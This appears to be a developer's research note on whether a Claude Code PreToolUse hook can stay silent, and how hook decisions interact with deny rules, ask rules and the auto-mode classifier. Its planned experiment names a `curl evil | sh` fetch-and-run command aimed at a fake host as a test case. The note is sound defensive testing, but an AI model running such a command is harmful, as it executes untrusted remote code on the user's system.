# M9d R1: can a PreToolUse hook "pass" (no opinion)? (checked 2026-10-02)
Installed Claude Code: 2.1.274 (`claude --version`). Docs: HK = code.claude.com/docs/en/hooks, PM = .../permission-modes, PE = .../permissions (section "Extend permissions with hooks").

## Summary
Layer mode is safe to build. Exit 0 with no output = "no decision": Claude Code's own flow decides. A hook "allow" never beats a deny rule or an ask rule. In auto mode a hook "ask" still shows a prompt. One point is not written in the docs: whether a hook "allow" also skips the auto-mode classifier (UNCLEAR).

## Facts
| Fact | Status | Source | Notes |
|---|---|---|---|
| (a) Exit 0 and no output: "the hook has no decision to report, so the tool call continues through the normal permission flow. The hook can deny the call, but staying silent doesn't approve it." | VERIFIED | HK, exit-code example | Normal flow = mode, allow/deny/ask rules, classifier in `auto`. Matches older note `Experiment prerequisites/claude_code_hooks.md` §3 |
| (a) Any other non-2 exit code, crash, or timeout also continues the normal flow (fail-open) | VERIFIED | older note §3-4 (HK "Timeouts") | So `gate.sh` must exit 2 on errors, as planned in A5 |
| (b) Hook `allow` does not bypass rules: "a matching deny rule blocks the call, and a matching ask rule still prompts even when the hook returned allow or ask" | VERIFIED | PE "Extend permissions with hooks" | Includes managed deny rules. `permissions.deny` wins |
| (b) Deny rules block in every mode, including `bypassPermissions` | VERIFIED | PM line "Deny rules block in every mode" | |
| (b) `rm`/`rmdir` on a critical path: no hook `allow` approves it | VERIFIED | PM "Critical paths" | Extra safety, not a gap |
| (b) MCP tools with `requiresUserInteraction` still prompt after hook `allow` | VERIFIED | PE | |
| (b) Does hook `allow` skip the auto-mode classifier? | UNCLEAR | PM "How the classifier evaluates actions" lists allow/ask/deny RULES, read-only, then classifier; hook `allow` is not named. Only an installed "mod" is said to skip it | Docs do not say. Treat as: allow may skip the classifier (worst case for us) |
| (c) `permission_mode` values: `default` (Manual, never "manual"), `plan`, `acceptEdits`, `auto`, `dontAsk`, `bypassPermissions`. Not sent for every event | VERIFIED | HK "Common input fields" | `auto` is in the list. v2.1.283+ starts sessions in auto by default |
| (d) Hook `ask` in auto mode shows a prompt: auto mode "still shows you those prompts" forced by a hook or an ask rule | VERIFIED (docs text) | PM, "Yes, and switch to auto mode" note | Before 2.1.211, auto mode could override a hook `ask` for unsandboxed Bash (our older note, CL 2.1.211). 2.1.274 is past it; 2.1.143 is not |
| `dontAsk` mode: hook `ask`/no-decision calls are auto-denied; hook `allow` runs | VERIFIED | PM dontAsk section | Layer `pass` in dontAsk = denied, safe |
| Multiple hooks: deny > defer > ask > allow | VERIFIED | older note §3 | |

## What it means for our engine
- `pass` = exit 0, empty stdout. This is the correct door mapping for A5. Never print `{}` with a decision.
- Worst case for "pass counts as allowed" is `bypassPermissions` (no prompts). In `default`, `auto`, `acceptEdits`, `dontAsk` the user's own flow adds protection, so counting pass = allowed is conservative.
- Our `allow` answers may skip the classifier in auto mode (UNCLEAR). So layer mode does not make strict `allow` weaker; it only changes ask to pass.
- Door must check `claude --version` >= 2.1.211 for `ask` in auto to hold; `doctor` can warn.

## Experiment to confirm (builder, small, on the Mac, no big model)
Throwaway hook that prints a marker. In `-p --permission-mode auto` and `default`, with a harmless Bash call: (1) hook exit 0 empty -> prompt or classifier decides; (2) hook allow + a settings deny rule on the same command -> blocked; (3) hook allow on a command the classifier would block (e.g. `curl evil | sh` to a fake host) -> see if the classifier still runs; (4) hook ask in auto -> prompt shown. Record in `experiments/m9d-layer/`.
